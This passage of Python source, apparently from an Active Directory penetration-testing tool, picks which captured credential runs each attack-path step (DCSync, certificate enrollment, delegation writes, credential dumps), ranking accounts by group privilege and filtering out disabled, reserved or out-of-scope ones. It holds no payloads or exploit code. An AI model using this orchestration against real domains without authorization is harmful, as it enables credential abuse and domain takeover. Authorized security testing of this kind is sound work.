            load_membership_snapshot,
        )

        snapshot = load_membership_snapshot(shell, domain)
        if not isinstance(snapshot, dict):
            return {}
        cache_key = (id(snapshot), str(domain or "").strip().lower())
        cached = _PRINCIPAL_GROUP_CLOSURE_CACHE.get(cache_key)
        if cached is not None and cached[0] is snapshot:
            return cached[1]

        user_members, computer_members, has_principals = build_group_member_index(
            snapshot,
            domain,
            include_computers=True,
        )
        if not has_principals:
            return {}
        closures: dict[str, set[str]] = {}
        for index in (user_members, computer_members):
            for group_label, members in index.items():
                for member in members:
                    sam = str(member or "").strip().split("@", 1)[0].strip().lower()
                    if sam:
                        closures.setdefault(sam, set()).add(group_label)
        if len(_PRINCIPAL_GROUP_CLOSURE_CACHE) >= _PRINCIPAL_GROUP_CLOSURE_CACHE_LIMIT:
            _PRINCIPAL_GROUP_CLOSURE_CACHE.clear()
        _PRINCIPAL_GROUP_CLOSURE_CACHE[cache_key] = (snapshot, closures)
        return closures
    except Exception as exc:  # noqa: BLE001 — ranking input is best-effort
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return {}


def _principal_privilege_rank(group_labels: set[str]) -> int:
    """Rank a principal by its own group memberships (higher = more privileged).

    Reuses the tier SSOT ``classify_principal_by_groups`` — there is no second
    principal-ranking taxonomy (``CLAUDE.md`` § Nomenclature Standard).
    """
    if not group_labels:
        return 0
    try:
        from adscan_internal.services.compromise_class import (  # noqa: PLC0415
            CompromiseClass,
            classify_principal_by_groups,
        )

        compromise_class = classify_principal_by_groups(sorted(group_labels))
        if compromise_class is CompromiseClass.DOMAIN_BREAKER:
            return 2
        if compromise_class is CompromiseClass.PRIVILEGED_ESCALATOR:
            return 1
    except Exception as exc:  # noqa: BLE001 — ranking input is best-effort
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
    return 0


def _candidate_tier_label(group_labels: set[str]) -> str:
    """Return the buyer-facing tier label for the picker, from the SAME rank the
    ranking uses, so the shown tier EXPLAINS the order (least first for a group).

    Reuses the tier SSOT (``_principal_privilege_rank`` -> ``PrivilegeTier`` ->
    ``privilege_tier_label``); there is no second tier taxonomy. Best-effort:
    a lookup failure renders no label rather than a wrong one.
    """
    try:
        from adscan_internal.services.compromise_class import (  # noqa: PLC0415
            PrivilegeTier,
            privilege_tier_label,
        )

        rank = _principal_privilege_rank(group_labels)
        tier = {
            2: PrivilegeTier.TIER0_DIRECT,
            1: PrivilegeTier.TIER0_ESCALATION_CAPABLE,
        }.get(rank, PrivilegeTier.TIER2)
        return privilege_tier_label(tier)
    except Exception as exc:  # noqa: BLE001 — label is best-effort
        telemetry.capture_exception(exc)
        return ""


def rank_execution_candidates(
    shell: Any,
    *,
    domain: str,
    candidates: list[str],
    from_label: str | None,
    context_username: str | None,
    source_is_group: bool = False,
) -> list[str]:
    """Order owned candidates so the FIRST one is the defensible actor.

    A non-interactive run takes the head of this list (the picker's default
    index), and the ownership gate reads the head to decide whether a usable
    credential exists — so the order is a correctness input, not presentation.
    Before this ranking the head was whichever credential happened to be
    captured first, which on one real engagement was ``guest``.

    Order, best first:

    1. the step's own source principal, when it is itself a candidate;
    2. the principal carried forward from the preceding step in this chain;
    3. by privilege, in a direction that depends on the SOURCE
       (``privilege_rank`` below, the tier SSOT ``classify_principal_by_groups``);
    4. otherwise the incoming order, preserved (a stable sort), so an ordering
       a caller already applied is never scrambled.

    The privilege direction in step 3 is the whole point of ``source_is_group``:

    * **single user/computer source** (``source_is_group=False``): the right on
      the edge is that principal's own, so when it is not itself a candidate the
      MOST privileged owned candidate is the safest fallback — unchanged.
    * **group source** (``source_is_group=True``, any group, the broad
      well-known ones — Domain Users, Authenticated Users, Everyone, Domain
      Computers, BUILTIN\\Users — above all): the right comes from the GROUP, so
      any member holds it. The defensible proof, matching ADscan's assume-breach
      threat model (``CLAUDE.md`` § "Who can START a domain-scope route"), is the
      LEAST privileged owned member — it is the member an attacker is likeliest
      to already hold, and it leaves the smallest, least confusing footprint in
      the client's logs. So the direction inverts: least privileged first.

    Two sinks override all of the above: a principal with no usable stored
    credential (it cannot authenticate — its only effect at the head of the list
    is to abort the step) and a well-known low-value account. Both are kept at
    the tail rather than dropped, so a step whose only candidates are sunk still
    has something to try. The source/context rungs (1, 2) still win over the
    privilege direction, so a route's own carried material leads regardless.

    Network-logon ordering (``order_logon_capable_first``) is applied by the
    caller AFTER this, since it is host-specific ground truth and must win.
    """
    if len(candidates) < 2:
        return list(candidates)

    from adscan_internal.services.credential_store_service import (  # noqa: PLC0415
        get_stored_domain_credential_for_user,
    )

    domains_data = getattr(shell, "domains_data", {}) or {}
    closures = _principal_group_closures(shell, domain)
    source_key = _normalize_account(from_label or "")
    context_key = _normalize_account(context_username or "")
    # A group source ranks its owned members LEAST privileged first (ascending
    # rank); every other source ranks MOST privileged first (descending).
    privilege_direction = 1 if source_is_group else -1

    def _sort_key(indexed: tuple[int, str]) -> tuple[int, int, int, int, int]:
        index, candidate = indexed
        key = _normalize_account(candidate)
        has_secret = bool(
            get_stored_domain_credential_for_user(
                domains_data, domain=domain, username=candidate
            )
        )
        sunk = (not has_secret) or (key in _LOW_VALUE_ACCOUNT_STEMS)
        return (
            1 if sunk else 0,
            0 if (source_key and key == source_key) else 1,
            0 if (context_key and key == context_key) else 1,
            privilege_direction * _principal_privilege_rank(closures.get(key, set())),
            index,
        )

    ordered = [
        candidate for _, candidate in sorted(enumerate(candidates), key=_sort_key)
    ]
    if ordered != list(candidates):
        print_info_debug(
            "[exec-user] Ranked candidates by source/context/privilege: "
            f"{', '.join(mark_sensitive(user, 'user') for user in ordered[:5])}"
        )
    return ordered


#: Source tag returned when every source-faithful candidate is known unusable.
UNUSABLE_PRINCIPALS_ONLY_TAG = "unusable_principals_only"


def resolve_execution_candidates(
    shell: Any,
    *,
    domain: str,
    context_username: str | None,
    summary: dict[str, Any],
    from_label: str | None,
    from_node_kind: str | None = None,
    host: str | None = None,
    strict_source: bool = False,
    relation: str | None = None,
    exclude_principals: Iterable[str] | None = None,
) -> tuple[list[str], str]:
    """The owned principals that could run a step, minus the ones that cannot sign in.

    Wraps :func:`_resolve_execution_candidates_unfiltered` (the source-ownership
    resolution, documented there) and removes every candidate the directory
    marks disabled or the domain reported disabled / locked out in this session
    (``account_usability.principal_unusable_reason``). An unusable principal is
    never the actor: choosing it costs the account a failed sign-in and the step
    its chance, which is what a disabled ``vagrant`` did six times in a GOAD run.
    The order of the usable candidates is kept, so the ranking still decides.
    When every candidate is unusable the step has no actor: the list is empty
    and the tag is :data:`UNUSABLE_PRINCIPALS_ONLY_TAG`, which the executor
    reports honestly instead of trying a principal it knows will be refused.

    ``exclude_principals`` names accounts this ONE step must not run as (an ESC
    enrollment never runs as the account it impersonates: that proves nothing).
    They are removed like the reserved cleanup account; when nothing else is
    left the list is empty and the tag is :data:`EXCLUDED_PRINCIPALS_ONLY_TAG`.
    """
    excluded_keys = frozenset(
        _normalize_account(name) for name in exclude_principals or () if _normalize_account(name)
    )
    candidates, source_tag = _resolve_execution_candidates_unfiltered(
        shell,
        domain=domain,
        context_username=context_username,
        summary=summary,
        from_label=from_label,
        from_node_kind=from_node_kind,
        host=host,
        strict_source=strict_source,
        relation=relation,
    )
    if not candidates:
        return candidates, source_tag
    # The client's cleanup account is reserved for undoing ADscan's changes: a
    # recovered copy of its secret is evidence, never an acting identity.
    from adscan_internal.services.reserved_principals import (  # noqa: PLC0415
        RESERVED_PRINCIPALS_ONLY_TAG,
        drop_reserved_principals,
    )

    unreserved = drop_reserved_principals(
        shell, domain, candidates, context=f"step actor for {from_label or '?'}"
    )
    if len(unreserved) != len(candidates):
        if not unreserved:
            if source_tag == "context_username" and context_username:
                # The carried credential is the cleanup account: treated as not
                # held, the step is resolved again from its own source.
                return resolve_execution_candidates(
                    shell,
                    domain=domain,
                    context_username=None,
                    summary=summary,
                    from_label=from_label,
                    from_node_kind=from_node_kind,
                    host=host,
                    strict_source=strict_source,
                    relation=relation,
                    exclude_principals=excluded_keys,
                )
            return [], RESERVED_PRINCIPALS_ONLY_TAG
        candidates = unreserved
    if excluded_keys:
        kept = [c for c in candidates if _normalize_account(c) not in excluded_keys]
        if len(kept) != len(candidates):
            print_info_debug(
                f"[exec-user] step actor for {markup_object_label(from_label or '?')}: left out "
                + ", ".join(
                    mark_sensitive(c, "user")
                    for c in candidates
                    if _normalize_account(c) in excluded_keys
                )
                + " (excluded for this step)"
            )
        if not kept:
            return [], EXCLUDED_PRINCIPALS_ONLY_TAG
        candidates = kept
    from adscan_internal.services.account_usability import (  # noqa: PLC0415
        partition_usable_principals,
    )

    usable, dropped = partition_usable_principals(shell, domain, candidates)
    if dropped:
        from adscan_internal.services._annotation_log_dedup import (  # noqa: PLC0415
            annotation_log_seen,
        )

        if not annotation_log_seen(
            ("exec-user-unusable", str(from_label or ""), ",".join(sorted(dropped)))
        ):
            print_info_debug(
                "[exec-user] Dropped candidate(s) that cannot sign in: "
                + ", ".join(
                    f"{mark_sensitive(user, 'user')} ({reason})"
                    for user, reason in dropped.items()
                )
            )
        if not usable:
            _UNUSABLE_CANDIDATES_BY_SOURCE[_exec_user_memo_key(domain, from_label)] = dict(dropped)
            return [], UNUSABLE_PRINCIPALS_ONLY_TAG
        candidates = usable
    in_scope, scoped_tag = _drop_candidates_outside_engagement_scope(
        shell, domain=domain, candidates=candidates, source_tag=source_tag, from_label=from_label
    )
    if (
        scoped_tag == SCOPE_EXCLUDED_PRINCIPALS_ONLY_TAG
        and source_tag == "context_username"
        and context_username
    ):
        # The credential the route carried belongs to an account the scope
        # excludes. It is treated as not held: the step is resolved again from
        # its own source, so another account that controls it may still run it.
        return resolve_execution_candidates(
            shell,
            domain=domain,
            context_username=None,
            summary=summary,
            from_label=from_label,
            from_node_kind=from_node_kind,
            host=host,
            strict_source=strict_source,
            relation=relation,
            exclude_principals=excluded_keys,
        )
    return in_scope, scoped_tag


#: The unusable candidates behind the last empty resolution, per step source,
#: so the executor can name them when it reports that the step has no actor.
_UNUSABLE_CANDIDATES_BY_SOURCE: dict[tuple[str, str], dict[str, str]] = {}

#: Source tag returned when the engagement scope excludes every candidate that
#: could run the step: the step has no actor, and that is a scope refusal.
SCOPE_EXCLUDED_PRINCIPALS_ONLY_TAG = "scope_excluded_principals_only"

#: Source tag returned when every candidate that could run the step is one the
#: caller excluded for this step (``exclude_principals``).
EXCLUDED_PRINCIPALS_ONLY_TAG = "excluded_principals_only"


def _drop_candidates_outside_engagement_scope(
    shell: Any,
    *,
    domain: str,
    candidates: list[str],
    source_tag: str,
    from_label: str | None,
) -> tuple[list[str], str]:
    """Remove the candidates the engagement scope excludes (the scope SSOT decides).

    An account the client excluded is never the identity a step runs as. This is
    the one list every actor selection reads (the gate, the readiness column,
    the executor and its picker), so an excluded account is neither chosen nor
    offered. The order of the remaining candidates is kept. When the scope
    removes all of them the tag is :data:`SCOPE_EXCLUDED_PRINCIPALS_ONLY_TAG`.
    Without an asset scope ``candidates`` comes back as it is.
    """
    from adscan_internal.services.engagement_scope_principals import (  # noqa: PLC0415
        actor_scope_refusal,
        prepare_accounts_for_scope,
    )

    kept: list[str] = []
    excluded: list[str] = []
    # The candidates are told to the session once; each is then judged (a read).
    prepare_accounts_for_scope(shell, candidates, domain=domain)
    for candidate in candidates:
        if actor_scope_refusal(shell, domain=domain, username=candidate, rung="candidate") is None:
            kept.append(candidate)
        else:
            excluded.append(candidate)
    if not excluded:
        return candidates, source_tag
    if kept:
        return kept, source_tag
    return [], SCOPE_EXCLUDED_PRINCIPALS_ONLY_TAG


def _resolve_execution_candidates_unfiltered(
    shell: Any,
    *,
    domain: str,
    context_username: str | None,
    summary: dict[str, Any],
    from_label: str | None,
    from_node_kind: str | None = None,
    host: str | None = None,
    strict_source: bool = False,
    relation: str | None = None,
) -> tuple[list[str], str]:
    """PURE, read-only resolution of the owned principals that could run a step.

    NO prompt, NO selection, NO side effects. Returns ``(candidates, source_tag)``
    — the ordered list of owned principals source-faithful to this step (empty
    when ADscan controls no valid source principal), plus a debug tag naming how
    they were derived. This is the SSOT every NON-execution consumer uses:

    * the actionability predicate (``is the candidate list non-empty?``),
    * the readiness ``N/M`` column and which steps are shown/selectable,
    * the pre-execution ownership gate.

    None of those fire the interactive picker — the ONE interactive selection
    lives in :func:`select_execution_user`, invoked only at actual step execution.

    When ``host`` is provided (a NETWORK-authenticating step — SMB/WinRM/RDP/
    MSSQL), candidate principals the host has already denied a network logon
    (ground truth in the logon-denied cache) are sunk to the end of the list, so
    the sole-candidate auto-select and the default prompt index prefer a
    logon-capable principal while never emptying the candidate set. ``host=None``
    (TGT/AS-REQ/scoped-ticket callers, or callers without a host in scope) leaves
    ordering unchanged — the denial is network-logon-specific and must not gate
    those flows.

    ``relation`` makes the carried-context decision EDGE-KIND-AWARE (see
    :func:`source_ownership_bucket`). A post-exploitation technique chained off a
    prior access edge (``carry_forward``) keeps the carried session as the actor;
    a control/delegation edge (``own_source``) requires owning the source
    principal by its actual type, so a stale carried context is dropped.

    ``from_node_kind`` and ``relation`` are DERIVED HERE when a caller does not
    supply them — from the graph node behind ``from_label`` and from the step in
    ``summary`` sourced at that label. Both are overrides, not the only source.
    Whether a source principal can hold a credential at all is a property of the
    step, so it must not depend on each of two dozen dispatch branches
    remembering to pass a keyword: when they did not, a group-sourced step fell
    through to "any stored credential" and executed as a principal that was not
    a member of the source group, while the ownership gate — which does pass the
    kind — had already approved the step for the real member. For a verifier that
    authenticates to a host (``AdminTo`` / ``CanRDP`` / ``CanPSRemote`` /
    ``SQLAccess``) that mismatch can even SUCCEED by an unrelated route and stamp
    the edge ``success`` naming the wrong actor, so the deliverable claims ADscan
    validated a grant it never tested.

    The returned list is RANKED (see :func:`rank_execution_candidates`): its head
    is the best actor, which is what the non-interactive picker default and the
    ownership gate both read.
    """

    def _preview_users(users: list[str], *, max_items: int = 5) -> str:
        """Return a compact debug preview of candidate usernames."""
        cleaned = [str(user).strip() for user in users if str(user).strip()]
        if not cleaned:
            return "[]"
        preview = cleaned[:max_items]
        rendered = ", ".join(mark_sensitive(user, "user") for user in preview)
        if len(cleaned) > max_items:
            rendered = f"{rendered}, +{len(cleaned) - max_items} more"
        return f"[{rendered}]"

    creds = getattr(shell, "domains_data", {}).get(domain, {}).get("credentials", {})
    cred_keys = (
        {
            _normalize_account(str(stored_user or "")): str(stored_user)
            for stored_user in creds.keys()
        }
        if isinstance(creds, dict)
        else {}
    )
    from_user = _normalize_account(from_label or "")
    # Derive the step's own properties when the caller did not state them. A
    # supplied value is authoritative (including an explicit "" from a caller
    # that already looked and found nothing); ``None`` means "not stated".
    if from_node_kind is None:
        from_node_kind = resolve_source_node_kind(shell, domain, from_label)
    if relation is None:
        relation = resolve_step_relation(summary, from_label)
    node_kind_lower = str(from_node_kind or "").strip().lower()
    bucket = source_ownership_bucket(relation)
    # Resolve membership for a group source OR any broad domain source (Domain
    # Users / Domain Computers may arrive with an unresolved node kind in
    # degraded/partial graphs — we still need the real None-vs-set distinction so
    # the indeterminate-membership fallback can fire).
    _resolve_membership = node_kind_lower == "group" or is_broad_domain_source(
        from_label, shell=shell, domain=domain
    )

    # Membership of the source group (SSOT; merges the implicit primary-group
    # [Domain Users] and well-known nesting). ``None`` = indeterminate (no
    # snapshot data — must NOT be read as "not a member"); a set = authoritative.
    member_sams_raw = _group_member_sams(shell, domain, from_label) if _resolve_membership else set()
    member_sams = member_sams_raw or set()

    # Carried-forward context: trust it by DEFAULT (the pre-execution ownership
    # gate and the target's own ACL check are the backstop), and DROP it only when
    # ADscan can prove it is the WRONG actor. The decision is EDGE-KIND-AWARE — a
    # carried context is dropped only for a control/ACL/delegation edge
    # (``own_source``) whose source we can prove the context does not control:
    #   * source is a USER the context does not match → drop; a user's ACE is
    #     exercised SOLELY by that user.
    #   * source is a COMPUTER → drop; a delegation/RBCD write (AllowedToDelegate)
    #     is minted only by the source COMPUTER ACCOUNT, never a carried user
    #     session (contrast a post-ex DumpLSA, which IS carry_forward and kept).
    #   * source is a GROUP with a CONFIRMED non-membership → drop; the context is
    #     not a real member and would run the write as the wrong principal (the
    #     DCSync-from-a-group-you-don't-control bug).
    # Everything else keeps the context: a post-ex carry_forward session, a
    # well-known all-principals source (every principal is a member), a group with
    # indeterminate/confirmed membership (runtime membership a snapshot can't see),
    # or an unknown node kind (conservative — the gate/ACL is the backstop).
    exec_username = _normalize_account(context_username or "")
    if exec_username:
        if not from_user or exec_username == from_user:
            print_info_debug(
                f"[exec-user] Using context username: {mark_sensitive(exec_username, 'user')}"
            )
            return [exec_username], "context_username"
        keep_context = True
        if bucket != "carry_forward" and not is_broad_domain_source(
            from_label, shell=shell, domain=domain
        ):
            if node_kind_lower == "user":
                keep_context = False
            elif node_kind_lower == "computer":
                keep_context = False
            elif node_kind_lower == "group":
                keep_context = member_sams_raw is None or exec_username in member_sams
        if keep_context:
            print_info_debug(
                f"[exec-user] Using context username: {mark_sensitive(exec_username, 'user')} "
                f"(bucket={bucket}, source={markup_object_label(from_label or '?')})"
            )
            return [exec_username], "context_username"
        print_info_debug(
            "[exec-user] Ignoring stale context username "
            f"{mark_sensitive(exec_username, 'user')}: the step source "
            f"{markup_object_label(from_label or '?')} is a control/ACL/delegation "
            "principal the context does not control; resolving the actor from the "
            "source instead."
        )

    if from_user and from_user in cred_keys:
        print_info_debug(
            f"[exec-user] Using from_label credential: {mark_sensitive(from_user, 'user')}"
        )
        return [from_user], "from_label_credential"
    if from_user and str(from_node_kind or "").strip().lower() == "user":
        print_info_debug(
            "[exec-user] Using from_label as execution user candidate without "
            "stored credential match."
        )
        return [from_user], "from_label_user_node"

    candidate_users: list[str] = []
    source_tag = "unresolved"

    # For Group from_label, membership is the SOURCE OF TRUTH for who can
    # execute the step.  The graph collector writes the edge from the
    # group that ACTUALLY holds the right (e.g. DCSync edges originate
    # from ``DOMAIN ADMINS`` / ``DOMAIN CONTROLLERS`` / ``ADMINISTRATORS``
    # — the groups granted ``DS-Replication-Get-Changes-All``). An owned
    # principal may act ONLY if it is a REAL member of that group (the
    # membership SSOT merges the implicit primary-group [Domain Users] and
    # nested membership). This is also what makes the multi-step carry-forward
    # work naturally: when a prior step produces a credential that is a real
    # member of the next step's ``from_label`` group (e.g. ADCSESC1 → a Domain
    # Admin that belongs to ``ADMINISTRATORS``), the next step picks it here.
    # There is intentionally NO ``affected_users`` fallback: the path's
    # entry-point users are never evidence of controlling a mid-path group, and
    # using them ran the write as the wrong principal (the DCSync-from-a-group-
    # you-don't-control bug).
    group_members_resolved = False
    if _resolve_membership and isinstance(creds, dict) and creds:
        matched_via_membership: list[str] = []
        # Sorted: the member set has no order, and the head of this list is who a
        # non-interactive run executes as. Without it the actor among equally
        # ranked members changed from one process to the next.
        for sam in sorted(member_sams):
            stored_key = cred_keys.get(sam)
            if stored_key:
                matched_via_membership.append(stored_key)

        if matched_via_membership:
            candidate_users = list(dict.fromkeys(matched_via_membership))
            group_members_resolved = True
            source_tag = "group_membership"
            # Suppress in batch mode (the readiness pass resolves the SAME
            # from_label across thousands of paths, emitting a byte-for-byte
            # identical line each time). One line per unique from_label is
            # enough; outside a batch scope this logs as before.
            from adscan_internal.services._annotation_log_dedup import (  # noqa: PLC0415
                annotation_log_seen,
            )

            if not annotation_log_seen(
                ("exec-user-membership", str(from_label or ""), str(len(candidate_users)))
            ):
                print_info_debug(
                    "[exec-user] Group-membership resolution: selected "
                    f"{len(candidate_users)} candidate(s) for "
                    f"from_label={markup_object_label(str(from_label or ''))}: "
                    f"{_preview_users(candidate_users)}"
                )
        elif member_sams_raw is None:
            # INDETERMINATE, not "nobody". No membership snapshot exists, so we
            # did not check and find nothing — we could not check at all. Both
            # read the same in the candidate list (a non-broad group stays
            # locked either way, per the doctrine below) but they are opposite
            # conclusions, and an operator debugging a locked step is owed the
            # difference.
            print_info_debug(
                "[exec-user] Group-membership resolution: membership of "
                f"group={markup_object_label(str(from_label or ''))} is "
                "INDETERMINATE (no membership snapshot for this domain); "
                "treating the source group as not controlled rather than "
                "assuming any stored credential is a member."
            )
        else:
            print_info_debug(
                "[exec-user] Group-membership resolution: no stored "
                "credential matches any actual member of "
                f"group={markup_object_label(str(from_label or ''))} "
                f"(members={len(member_sams)}); the source group is not controlled."
            )

    # Broad source where any owned principal legitimately acts:
    #   * a well-known "all principals" SID (Everyone / Authenticated Users /
    #     BUILTIN Users) — always; or
    #   * a domain-wide group (Domain Users / Domain Computers) whose real
    #     membership is INDETERMINATE (no snapshot) — every domain principal is a
    #     member, so a missing snapshot must not over-block it. When membership is
    #     KNOWN, the real member intersection above is authoritative and this
    #     fallback does not fire. A NON-broad group (Administrators, Domain Admins)
    #     stays unresolved -> locked even when membership is indeterminate.
    broad_any_owned = is_wellknown_all_principals_source(
        from_label, shell=shell, domain=domain
    ) or (
        is_broad_domain_source(from_label, shell=shell, domain=domain)
        and member_sams_raw is None
    )
    if not candidate_users and broad_any_owned and cred_keys:
        candidate_users = [str(stored_user) for stored_user in creds.keys()]
        source_tag = "broad_source"
        print_info_debug(
            "[exec-user] Broad source "
            f"{markup_object_label(str(from_label or ''))}: any owned principal is a "
            f"member ({len(candidate_users)} candidate(s))."
        )

    # NEVER blind-pick for a post-ex step that authenticates to its SOURCE host
    # (the dump family + HasSession). Its actor is the session a PRIOR access step
    # in the chain established on that host, resolved by the executor via
    # carry_forward_foothold_actor (the same predicate the ownership gate uses).
    # Falling back to "any stored credential" here would run the dump as an
    # arbitrary principal that never obtained the foothold — the latent false
    # positive that only ever "worked" because exactly one credential was stored.
    # Left unresolved, exactly like the strict path, so the gate and the executor
    # stay in agreement. Other carry_forward relations (XpCmdshell, coercion,
    # ScheduledTask) keep their existing resolution — they are NOT in this set.
    from adscan_internal.services.execution_credential_scope import (  # noqa: PLC0415
        relation_authenticates_to_source_host,
    )

    if (
        not candidate_users
        and not strict_source
        and isinstance(creds, dict)
        and creds
        and node_kind_lower != "group"
        and not relation_authenticates_to_source_host(relation)
    ):
        print_info_debug(
            "[exec-user] No source-faithful actor; falling back to all stored credentials "
            f"(from_node_kind={mark_sensitive(node_kind_lower or 'unknown', 'detail')})."
        )
        candidate_users = [str(stored_user) for stored_user in creds.keys()]
        source_tag = "all_stored_credentials"
    elif (
        not candidate_users
        and strict_source
        and node_kind_lower != "group"
    ):
        # Ownership-gate (strict) path: the SOURCE principal is not owned via any
        # source-faithful route (from_label credential, group membership, or a
        # path-affected principal). Do NOT fall back to "any stored credential" —
        # that is exactly the over-count that offers a step whose real source we
        # do not control. Leave the actor unresolved so the gate locks the step.
        print_info_debug(
            "[exec-user] Strict source resolution: no source-faithful actor for "
            f"from_label={markup_object_label(str(from_label or '?'))}; "
            "not falling back to any stored credential."
        )
    elif (
        not candidate_users
        and node_kind_lower == "group"
        and not group_members_resolved
    ):
        # Group from_label AND no owned member.  Without an owned real member we
        # can't safely fall back to "any stored cred" (that would invent a
        # privilege the principal doesn't hold — the DCSync-from-a-group-you-
        # don't-control bug). Leave the actor unresolved so the gate locks it.
        print_info_debug(
            "[exec-user] Group from_label with no owned member: "
            "no stored credential is a real member of the source group. "
            "Skipping fallback to avoid selecting a non-member principal."
        )

    if candidate_users:
        candidate_users = list(dict.fromkeys(candidate_users))
        # Rank BEFORE the host-specific ordering, so logon-denial ground truth
        # (per-host and observed) still wins the head of the list.
        candidate_users = rank_execution_candidates(
            shell,
            domain=domain,
            candidates=candidate_users,
            from_label=from_label,
            context_username=context_username,
            # A group source (``_resolve_membership`` covers every group kind AND
            # the broad well-known ones) ranks its owned members least privileged
            # first; a single user/computer source keeps most privileged first.
            source_is_group=_resolve_membership,
        )
        if host:
            # Network-auth step: prefer a logon-capable principal (denied ones
            # sink to the tail, retained as last resort). Single source.
            from adscan_internal.services.credential_store_service import (  # noqa: PLC0415
                order_logon_capable_first,
            )

            candidate_users = order_logon_capable_first(
                getattr(shell, "domains_data", {}) or {},
                domain,
                host=host,
                candidates=candidate_users,
            )
        stored_credential_preview = (
            _preview_users([str(stored_user) for stored_user in creds.keys()])
            if isinstance(creds, dict)
            else "[]"
        )
        # Suppress in batch mode: the readiness pass resolves the SAME from_label
        # across thousands of paths and prints this identical line each time. One
        # line per unique (from_label, candidate count) is enough; outside a batch
        # scope this logs as before.
        from adscan_internal.services._annotation_log_dedup import (  # noqa: PLC0415
            annotation_log_seen,
        )

        if not annotation_log_seen(
            ("exec-user-found", str(from_label or ""), str(len(candidate_users)))
        ):
            print_info_debug(
                "[exec-user] Found "
                f"{len(candidate_users)} candidate user(s) with stored credentials. "
                f"candidates={_preview_users(candidate_users)} "
                f"stored_credentials={stored_credential_preview}"
            )
        return candidate_users, source_tag

    print_info_debug(
        "[exec-user] No execution user resolved: "
        f"from_label={from_label!r}, node_kind={node_kind_lower!r}, "
        f"bucket={bucket!r}, group_member_count={len(member_sams)}"
    )
    return [], "unresolved"


def select_execution_user(
    shell: Any,
    *,
    domain: str,
    candidates: list[str],
    source_tag: str,
    from_label: str | None,
    relation: str | None = None,
    max_options: int = 20,
) -> tuple[str | None, str]:
    """The ONE interactive seam that picks WHICH owned principal runs a step.

    Fires the "Select a user to execute this step" prompt at EXACTLY this call
    site — invoked only when the operator actually executes a step. Read-only
    consumers (annotation, readiness, actionability, the pre-execution gate) call
    :func:`resolve_execution_candidates` directly and NEVER reach here, so merely
    computing the display never prompts.

    Rules:
    * empty candidate list -> unresolved (nothing to run from);
    * a single candidate -> auto-select, no prompt;
    * a choice already memoized for this step's SOURCE in the current run ->
      reuse it silently (so the same step / source is never re-asked);
    * non-interactive runs auto-resolve to the default index (``shell.
      _questionary_select`` delegates to the centralized helper).

    Net effect: the operator is prompted AT MOST ONCE per source principal per run.

    ``default_idx=0`` is deliberate and only defensible because
    :func:`resolve_execution_candidates` hands back a RANKED list (see
    :func:`rank_execution_candidates`): index 0 is the best candidate, not the
    first credential that happened to be captured. Do not add a second ordering
    here — the ranking belongs beside the candidate set, where the ownership
    gate reads it too.
    """
    if not candidates:
        if source_tag == UNUSABLE_PRINCIPALS_ONLY_TAG:
            dropped = _UNUSABLE_CANDIDATES_BY_SOURCE.get(
                _exec_user_memo_key(domain, from_label), {}
            )
            names = ", ".join(
                f"{mark_sensitive(user, 'user')} ({reason})" for user, reason in dropped.items()
            )
            print_warning(
                "No account can run this step: every account that controls "
                f"{markup_object_label(from_label or '?')} is unable to sign in"
                + (f": {names}." if names else ".")
                + " The step is not attempted, so no account is sent a sign-in it would refuse."
            )
        elif source_tag == SCOPE_EXCLUDED_PRINCIPALS_ONLY_TAG:
            print_info(
                "No account can run this step: every account that controls "
                f"{markup_object_label(from_label or '?')} is excluded from the "
                "engagement scope. The step is not executed."
            )
        else:
            from adscan_internal.services.reserved_principals import (  # noqa: PLC0415
                RESERVED_PRINCIPALS_ONLY_TAG,
            )

            if source_tag == RESERVED_PRINCIPALS_ONLY_TAG:
                print_info(
                    "No account can run this step: the only account that controls "
                    f"{markup_object_label(from_label or '?')} is the cleanup account, "
                    "which ADscan keeps to undo its own changes and never acts as. "
                    "The step is not executed."
                )
        return None, source_tag

    if len(candidates) == 1:
        print_info_debug(
            f"[exec-user] Auto-selected sole candidate: {mark_sensitive(candidates[0], 'user')}"
        )
        return _normalize_account(candidates[0]), source_tag

    memo_key = _exec_user_memo_key(domain, from_label)
    normalized_candidates = {_normalize_account(user) for user in candidates}
    memoized = _get_exec_user_memo(shell, memo_key)
    if memoized and memoized in normalized_candidates:
        print_info_debug(
            "[exec-user] Reusing memoized execution-user selection for source "
            f"{markup_object_label(from_label or '?')}: "
            f"{mark_sensitive(memoized, 'user')} (not re-prompting)."
        )
        return memoized, "memoized_selection"

    creds = getattr(shell, "domains_data", {}).get(domain, {}).get("credentials", {})
    cred_keys = (
        {_normalize_account(str(user or "")): str(user) for user in creds.keys()}
        if isinstance(creds, dict)
        else {}
    )

    marked_domain = mark_sensitive(domain, "domain")
    print_panel(
        "\n".join(
            [
                f"Domain: {marked_domain}",
                f"Users with stored credentials: {len(candidates)}",
            ]
        ),
        title=Text("Select Execution User", style=f"bold {BRAND_COLORS['info']}"),
        border_style=BRAND_COLORS["info"],
        expand=False,
    )

    if hasattr(shell, "_questionary_select"):
        # Label each candidate's tier so the operator sees WHY the order is what
        # it is (least privileged first for a group source). Same tier SSOT as
        # the ranking, so the badge and the order cannot disagree.
        closures = _principal_group_closures(shell, domain)
        options: list[str] = []
        for user in candidates[:max_options]:
            tier = _candidate_tier_label(closures.get(_normalize_account(user), set()))
            label = mark_sensitive(user, "user")
            options.append(f"{label}  [{tier}]" if tier else label)
        if len(candidates) > max_options:
            options.append(
                f"Enter username (showing {max_options} of {len(candidates)})"
            )
        options.append("Cancel")
        idx = _prompt_events.ask_as("ace_step_execution.select_execution_user.select_user_execute_step", shell._questionary_select)(
            "Select a user to execute this step:",
            options,
            default_idx=0,
        )
        if idx is None or idx >= len(options) - 1:
            print_info_debug("[exec-user] User selection cancelled.")
            return None, "cancelled"
        if len(candidates) > max_options and idx == len(options) - 2:
            manual_user = _prompt_events.ask_as("ace_step_execution.select_execution_user.enter_username", Prompt.ask)("Enter username")
            if not manual_user:
                print_info_debug("[exec-user] Manual username entry empty.")
                return None, "manual_empty"
            normalized = _normalize_account(manual_user)
            if not normalized:
                print_info_debug("[exec-user] Manual username entry invalid.")
                print_warning("Invalid username entered.")
                return None, "manual_invalid"
            stored = cred_keys.get(normalized)
            if not stored:
                marked_user = mark_sensitive(normalized, "user")
                print_warning(
                    f"No stored credential found for {marked_user}. "
                    "Please select a user with saved credentials."
                )
                print_info_debug(
                    f"[exec-user] Manual username not in credentials: {marked_user}"
                )
                return None, "manual_missing_credential"
            # A typed name passes the same scope check as a listed one: the
            # picker never lets an excluded account become the acting identity.
